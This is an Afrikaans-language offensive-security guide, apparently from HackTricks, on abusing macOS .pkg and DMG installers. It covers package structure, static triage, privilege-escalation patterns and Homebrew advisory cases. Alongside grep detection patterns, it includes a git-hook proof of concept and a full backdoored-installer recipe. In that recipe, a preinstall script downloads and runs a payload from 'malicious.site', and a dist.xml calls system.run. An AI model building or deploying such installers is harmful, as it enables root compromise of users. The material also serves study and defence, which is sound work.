# <span class="translation-source-anchor" id="macos-installers-abuse"></span>Misbruik van macOS-installeerders

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="pkg-basic-information"></span>Basiese inligting oor pkg-lêers

'n macOS-**installeerderpakket** (ook bekend as 'n `.pkg`-lêer) is 'n lêerformaat wat macOS gebruik om sagteware te **versprei**. Hierdie lêers is soos 'n **boks wat alles bevat wat 'n stuk sagteware** nodig het om korrek geïnstalleer te word en te werk.

Die pakketlêer self is 'n argief wat 'n **hiërargie van lêers en gidse bevat wat op die teikenrekenaar geïnstalleer sal word** . Dit kan ook **skrifte** bevat om take voor en ná die installasie uit te voer, soos om konfigurasielêers op te stel of ou weergawes van die sagteware op te ruim.

### <span class="translation-source-anchor" id="package-structure"></span>Pakketstruktuur

<figure><img src="../../../images/Pasted Graphic.png" alt="https://www.youtube.com/watch?v=iASSG0_zobQ"><figcaption></figcaption></figure>

- **Distribution (xml)**: Aanpassings (titel, verwelkomingsteks…) en kontroles vir skrifte/installering
- **PackageInfo (xml)**: Inligting, installasievereistes, installasieligging, paaie na skrifte om uit te voer
- **Bill of materials (bom)**: Lys van lêers om te installeer, by te werk of te verwyder, met lêertoestemmings
- **Payload (gzip-saamgeperste CPIO-argief)**: Lêers om in die `install-location` van PackageInfo te installeer
- **Scripts (gzip-saamgeperste CPIO-argief)**: Voor- en ná-installasieskrifte en ander hulpbronne wat na 'n tydelike gids onttrek word vir uitvoering.

### <span class="translation-source-anchor" id="decompress"></span>Dekompresseer

```bash
# Tool to directly get the files inside a package
pkgutil --expand "/path/to/package.pkg" "/path/to/out/dir"

# Get the files in a more manual way
mkdir -p "/path/to/out/dir"
cd "/path/to/out/dir"
xar -xf "/path/to/package.pkg"

# Decompress also the CPIO gzip compressed ones
cat Scripts | gzip -dc | cpio -i
cpio -i < Scripts
```

Om die inhoud van die installeerder te bekyk sonder om dit met die hand te dekompresseer, kan jy ook die gratis hulpmiddel [**Suspicious Package**](https://mothersruin.com/software/SuspiciousPackage/) gebruik.

### <span class="translation-source-anchor" id="static-triage-shortcuts"></span>Kortpaaie vir statiese triage

As die doel ontleding is, probeer om **nie die pakket eers met `Installer.app` oop te maak nie**. Sommige pakkette kan kode uitvoer sodra Installer hulle oopmaak (byvoorbeeld via `system.run()` of installeerderinproppe), dus is vanlyn onttrekking gewoonlik die veiliger beginpunt.

```bash
PKG="Suspicious.pkg"
OUT="/tmp/pkg-audit"

# Preserve Distribution, scripts, resources and nested component pkgs
pkgutil --expand-full "$PKG" "$OUT"

# Signature / policy checks
pkgutil --check-signature "$PKG"
spctl -a -vv -t install "$PKG"

# Quick hunting: scripts, BOM contents and interesting primitives
find "$OUT" -type f \( -name preinstall -o -name postinstall \) -print -exec head -n 1 {} \;
find "$OUT" -type f \( -name Bom -o -name '*.bom' \) -exec lsbom -pf {} \; 2>/dev/null
xmllint --format "$OUT/Distribution" 2>/dev/null | sed -n '1,200p'
rg -n 'system\.(run|runOnce)|<script>|launchctl|osascript|curl|chmod 4[0-7]{3}|sudo -u |\$USER|\$HOME|/tmp/|/var/tmp/' "$OUT"
```

## <span class="translation-source-anchor" id="dmg-basic-information"></span>Basiese inligting oor DMG-lêers

DMG-lêers, of Apple-skyfbeelde, is 'n lêerformaat wat Apple se macOS vir skyfbeelde gebruik. 'n DMG-lêer is in wese 'n **monteerbare skyfbeeld** (dit bevat sy eie lêerstelsel) wat rou blokdata bevat, wat gewoonlik saamgepers en soms geënkripteer is. Wanneer jy 'n DMG-lêer oopmaak, **monteer macOS dit asof dit 'n fisiese skyf is**, sodat jy toegang tot die inhoud daarvan kan verkry.

> [!CAUTION]
> Let daarop dat **`.dmg`** -installeerders **soveel formate ondersteun** dat sommige daarvan, wat kwesbaarhede bevat het, in die verlede misbruik is om **kerntoepassing van kode** te verkry.

### <span class="translation-source-anchor" id="disk-image-structure"></span>Skyfbeeldstruktuur

<figure><img src="../../../images/image (225).png" alt=""><figcaption></figcaption></figure>

Die hiërargie van 'n DMG-lêer kan verskil na gelang van die inhoud. Vir toepassings-DMG-lêers volg dit egter gewoonlik hierdie struktuur:

- Boonste vlak: Dit is die wortel van die skyfbeeld. Dit bevat dikwels die toepassing en moontlik 'n skakel na die Toepassings-gids.
  - Toepassing (.app): Dit is die werklike toepassing. In macOS is 'n toepassing tipies 'n pakket wat baie afsonderlike lêers en gidse bevat waaruit die toepassing bestaan.
  - Skakel na Toepassings: Dit is 'n kortpad na die Toepassings-gids in macOS. Die doel hiervan is om dit vir jou maklik te maak om die toepassing te installeer. Jy kan die .app-lêer na hierdie kortpad sleep om die toepassing te installeer.

## <span class="translation-source-anchor" id="privesc-via-pkg-abuse"></span>Voorregte-eskalasie deur pakketmisbruik

### <span class="translation-source-anchor" id="execution-from-public-directories"></span>Uitvoering vanuit publieke gidse

As ’n voor- of na-installasieskrip ’n lêer soos **`/var/tmp/Installerutil`** uitvoer en ’n aanvaller daardie lêer kan vervang, kan die aanvaller voorregte eskaleer wanneer die installeerder dit aanroep. Die aangehaalde praatjies en deurloop wys variasies van hierdie onveilige patroon met eksterne skrifte.<sup>[[1]](#references)</sup><sup>[[3]](#references)</sup><sup>[[4]](#references)</sup>

<figure><img src="../../../images/Pasted Graphic 5.png" alt="https://www.youtube.com/watch?v=iASSG0_zobQ"><figcaption><p><a href="https://www.youtube.com/watch?v=kCXhIYtODBg">https://www.youtube.com/watch?v=kCXhIYtODBg</a></p></figcaption></figure>

### AuthorizationExecuteWithPrivileges

Dit is ’n [publieke funksie](https://developer.apple.com/documentation/security/1540038-authorizationexecutewithprivileg) wat verskeie installeerders en opdateringsprogramme aanroep om **iets as root uit te voer**. Hierdie funksie aanvaar die **pad** van die **lêer** wat as parameter **uitgevoer** moet word; as ’n aanvaller hierdie lêer egter kan **wysig** , sal hy die uitvoering daarvan as root kan **misbruik** om **voorregte te eskaleer**.

```bash
# Breakpoint in the function to check which file is loaded
(lldb) b AuthorizationExecuteWithPrivileges
# You could also check FS events to find this misconfig
```

Vir meer inligting, kyk na hierdie praatjie: [https://www.youtube.com/watch?v=lTOItyjTTkw](https://www.youtube.com/watch?v=lTOItyjTTkw)<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="environment-and-shebang-abuse"></span>Misbruik van omgewingsveranderlikes en shebangs

Moderne PackageKit-foute het gewys dat installeerderskrifte dikwels as **vertroude root-kode** uitgevoer word terwyl ’n aanvallerbeheerde konteks steeds naby gehou word. Let tydens die ouditering van verskafferpakkette veral op:

- Dopinterpreteerders soos `#!/bin/zsh` / `#!/bin/bash`
- Aanroepe soos `sudo -u $USER`, `launchctl asuser`, of enige logika wat `$USER`, `$HOME`, `PATH`, `TMPDIR` of relatiewe paaie vertrou
- Nie-dopinterpreteerders wat gebruikergestuurde init-lêers of biblioteke kan laai

```bash
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -type f \( -name preinstall -o -name postinstall \) -exec sh -c 'printf "\n### %s\n" "$1"; head -n 1 "$1"' sh {} \;
rg -n '^#!/bin/(zsh|bash)|sudo -u |launchctl asuser|\$USER|\$HOME|PATH=|/usr/bin/env ' /tmp/target-pkg
```

Raadpleeg [die algemene macOS-bladsy oor voorregte-eskalasie](../macos-privilege-escalation.md) vir die PackageKit-rootomgewingsfout van 2024 (`~/.zshenv` / `~/.bash*`-erfenis tydens gebruiker-geïnisieerde installasies). As die pakket **deur Apple onderteken** is, kan dieselfde skrifprobleem **relevant wees vir SIP/TCC** , omdat `system_installd` moontlik `com.apple.rootless.install.heritable` dra; sien [die SIP-bladsy](../macos-security-protections/macos-sip.md).<sup>[[5]](#references)</sup><sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="stateful-inputs-and-implicit-callbacks"></span>Toestandvolle invoer en implisiete terugroepe

Moenie die hersiening tot ooglopende opdrag-inspuiting beperk nie. ’n Root-`preinstall`/`postinstall` kan ’n vertrouensgrens oorsteek wanneer dit **toestand gebruik wat reeds voor die installasie bestaan het**: voorspelbare lêers in `/tmp` of `/var/tmp`, ’n bestaande gebruikersskryfbare installasiegids, konfigurasielêers, bewaarplekmetadata of ’n gebruikersnaam wat later aan `chown` deurgegee word.<sup>[[9]](#references)[[10]](#references)</sup>

Twee onlangse Homebrew-installeerderfoute illustreer herbruikbare variasies:

- **Aanvallergekose eienaarskap:** ’n pakketgebruiker-oorskrywing is uit die voorspelbare `/var/tmp/.homebrew_pkg_user.plist` gelees sonder om die eienaar, modus, ACL’s, simboliese-skakelstatus of herkoms daarvan te valideer. ’n Gebruiker met lae voorregte kon sy eie rekening kies, waarna ’n latere root-`postinstall` die eienaarskap van die Homebrew-boom en kas rekursief aan daardie rekening sou oordra. Dit was ’n fout in voorregtoewysing, nie dop-inspuiting nie.<sup>[[9]](#references)</sup>
- **Gereedskap-terugroepe vanuit ’n bestaande boom:** ’n wortel-`postinstall` het `git checkout` binne ’n installasie uitgevoer wat doelbewus deur sy gewone gebruiker skryfbaar gemaak is. Die plasing van ’n uitvoerbare `.git/hooks/post-checkout` het dus ’n latere GUI-/MDM-pakketopgradering in kode-uitvoering as wortelgebruiker omskep. Op die Intel-pad het die samevoeging van die verpakte `.git`-gids met die bestaande bewaarplek ook aanvaller-bygevoegde hake behou.<sup>[[10]](#references)</sup>

Die tweede primitief is maklik om tydens ’n gemagtigde toets te modelleer; die sneller tree eers in werking wanneer die kwesbare bevoorregte installeerder later ’n Git-bewerking uitvoer wat hake kan aktiveer.<sup>[[10]](#references)</sup>

```bash
repo=/path/to/user-writable/install
mkdir -p "$repo/.git/hooks"
cat > "$repo/.git/hooks/post-checkout" <<'EOF'
#!/bin/sh
id > /tmp/pkg-post-checkout-context
EOF
chmod +x "$repo/.git/hooks/post-checkout"
# Wait for the privileged .pkg install/upgrade; do not invoke it as root just to test.
```

Pak geneste pakkette uit en karteer elke aanvaller-beheerde bron na ’n bevoorregte eindpunt. Soek, benewens direkte uitvoering, ook na ontleders, eienaarskapveranderinge en nutsprogramme met inprop-/haakmeganismes.<sup>[[9]](#references)[[10]](#references)</sup>

```bash
PKG=Target.pkg
OUT=$(mktemp -d)
pkgutil --expand-full "$PKG" "$OUT"
grep -RniE '(/var/tmp|/tmp|defaults[[:space:]]+read|PlistBuddy|chown[[:space:]]+-R)' "$OUT"
grep -RniE '(^|[;&|[:space:]])(git|svn|hg|npm|pip|ruby|python)[[:space:]]' "$OUT"
grep -RniE '(checkout|reset|submodule|hooksPath|GIT_(DIR|CONFIG)|PYTHONPATH|RUBYOPT)' "$OUT"
```

Vir verharding, skuif bevoorregte invoere na ’n wortelbesitte voorbereidingsgids en bekragtig elke pad onmiddellik voor gebruik (gewone lêer, verwagte eienaar/modus, geen onveilige ACL nie, en geen deurkruising van simboliese skakels nie). Vermy dit om eienaarskap rekursief vanaf ’n onbetroubare identiteit te verander. Wanneer Git oor ’n voorafbestaande boom moet loop, onderdruk terugroepe uitdruklik (byvoorbeeld, `git -c core.hooksPath=/dev/null ...`) of vervang die bewaarplekmetadata atomies voordat Git uitgevoer word.<sup>[[9]](#references)[[10]](#references)</sup>

### <span class="translation-source-anchor" id="execution-by-mounting"></span>Uitvoering deur montering

As ’n installeerder na `/tmp/fixedname/bla/bla` skryf, is dit moontlik om ’n montering oor `/tmp/fixedname` te **skep** met noowners, sodat jy **enige lêer tydens die installasie kan wysig** om die installasieproses te misbruik.

’n Voorbeeld hiervan is **CVE-2021-26089** , waarmee ’n **periodieke skrip oorskryf** kon word om uitvoering as wortelgebruiker te verkry. Vir meer inligting, kyk na die praatjie: [**OBTS v4.0: "Mount(ain) of Bugs" - Csaba Fitzl**](https://www.youtube.com/watch?v=jSYPazD4VcE)<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="pkg-as-malware"></span>pkg as wanware

### <span class="translation-source-anchor" id="empty-payload"></span>Leë loonvrag

Dit is moontlik om bloot ’n **`.pkg`** -lêer te genereer met **voor- en na-installasieskripte** , sonder enige werklike loonvrag buiten die wanware in die skripte.<sup>[[2]](#references)</sup>

### JS in Distribution-XML

Dit is moontlik om **`<script>`** -merkers by die **Distribution-XML** -lêer van die pakket te voeg; daardie kode sal uitgevoer word en kan **opdragte uitvoer** met behulp van **`system.run`**:

<figure><img src="../../../images/image (1043).png" alt=""><figcaption></figcaption></figure>

In Distribution-pakkette hang dit gewoonlik daarvan af of die topvlak-`Distribution`-lêer eksterne skripte aktiveer, byvoorbeeld met `allow-external-scripts="true"`. Daarom is dit nie genoeg om slegs `preinstall` / `postinstall` na te gaan nie: die **Distribution-XML self** kan `installation-check`- / `volume-check`-hake en direkte uitvoeringspaaie via `system.run()` / `system.runOnce()` bevat.

```bash
xmllint --format Distribution | sed -n '1,200p'
rg -n 'allow-external-scripts|system\.(run|runOnce)|installation-check|volume-check|function ' Distribution
```

### <span class="translation-source-anchor" id="backdoored-installer"></span>Agterdeurgang-installeerder

Kwaadwillige installeerder wat ’n skrip en JS-kode binne dist.xml gebruik

```bash
# Package structure
mkdir -p pkgroot/root/Applications/MyApp
mkdir -p pkgroot/scripts

# Create preinstall scripts
cat > pkgroot/scripts/preinstall <<EOF
#!/bin/bash
echo "Running preinstall script"
curl -o /tmp/payload.sh http://malicious.site/payload.sh
chmod +x /tmp/payload.sh
/tmp/payload.sh
exit 0
EOF

# Build package
pkgbuild --root pkgroot/root --scripts pkgroot/scripts --identifier com.malicious.myapp --version 1.0 myapp.pkg

# Generate the malicious dist.xml
cat > ./dist.xml <<EOF
<?xml version="1.0" encoding="utf-8"?>
<installer-gui-script minSpecVersion="1">
    <title>Malicious Installer</title>
    <options allow-external-scripts="true" customize="allow" require-scripts="true"/>
    <script>
        <![CDATA[
        function installationCheck() {
            if (system.isSandboxed()) {
                my.result.title = "Cannot install in a sandbox.";
                my.result.message = "Please run this installer outside of a sandbox.";
                return false;
            }
            return true;
        }
        function volumeCheck() {
            return true;
        }
        function preflight() {
            system.run("/path/to/preinstall");
        }
        function postflight() {
            system.run("/path/to/postinstall");
        }
        ]]>
    </script>
    <choices-outline>
        <line choice="default">
            <line choice="myapp"/>
        </line>
    </choices-outline>
    <choice id="myapp" title="MyApp">
        <pkg-ref id="com.malicious.myapp"/>
    </choice>
    <pkg-ref id="com.malicious.myapp" installKBytes="0" auth="root">#myapp.pkg</pkg-ref>
</installer-gui-script>
EOF

# Build final
productbuild --distribution dist.xml --package-path myapp.pkg final-installer.pkg
```



## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [DEF CON 27 - Pkg’s uitpak: ’n Kykie binne Macos-installeerderpakkette en algemene sekuriteitsfoute](https://www.youtube.com/watch?v=iASSG0_zobQ)
- [2] [OBTS v4.0: "Die wilde wêreld van macOS-installeerders" - Tony Lambert](https://www.youtube.com/watch?v=Eow5uNHtmIg)
- [3] [DEF CON 27 - Pkg’s uitpak: ’n Kykie binne MacOS-installeerderpakkette](https://www.youtube.com/watch?v=kCXhIYtODBg)
- [4] [RedTeamRecipe – macOS-rooispanwerk: Ontginning van installeerderpakkette](https://redteamrecipe.com/macos-red-teaming?utm_source=pocket_shared#heading-exploiting-installer-packages)
- [5] [CVE-2024-27822: Privilege-eskalasie in macOS PackageKit](https://khronokernel.com/macos/2024/06/03/CVE-2024-27822.html)
- [6] [Om SIP te breek met Apple-ondertekende pakkette](https://www.l3harris.com/newsroom/editorial/2024/03/breaking-sip-apple-signed-packages)
- [7] [OBTS v4.0: "Berg van foute" - Csaba Fitzl](https://www.youtube.com/watch?v=jSYPazD4VcE)
- [8] [DEF CON 25 - Patrick Wardle - Dood deur 1000 installeerders op macOS en alles is stukkend!](https://www.youtube.com/watch?v=lTOItyjTTkw)
- [9] [Homebrew se macOS-installeerder vertrou ’n gebruiker-beheerde package-user-plist](https://github.com/Homebrew/brew/security/advisories/GHSA-59v8-x8q4-px5c)
- [10] [Wortelkode-uitvoering via Git-hooke in ’n macOS PKG-postinstallasie](https://github.com/Homebrew/brew/security/advisories/GHSA-6689-q779-c33m)
{{#include ../../../banners/hacktricks-training.md}}
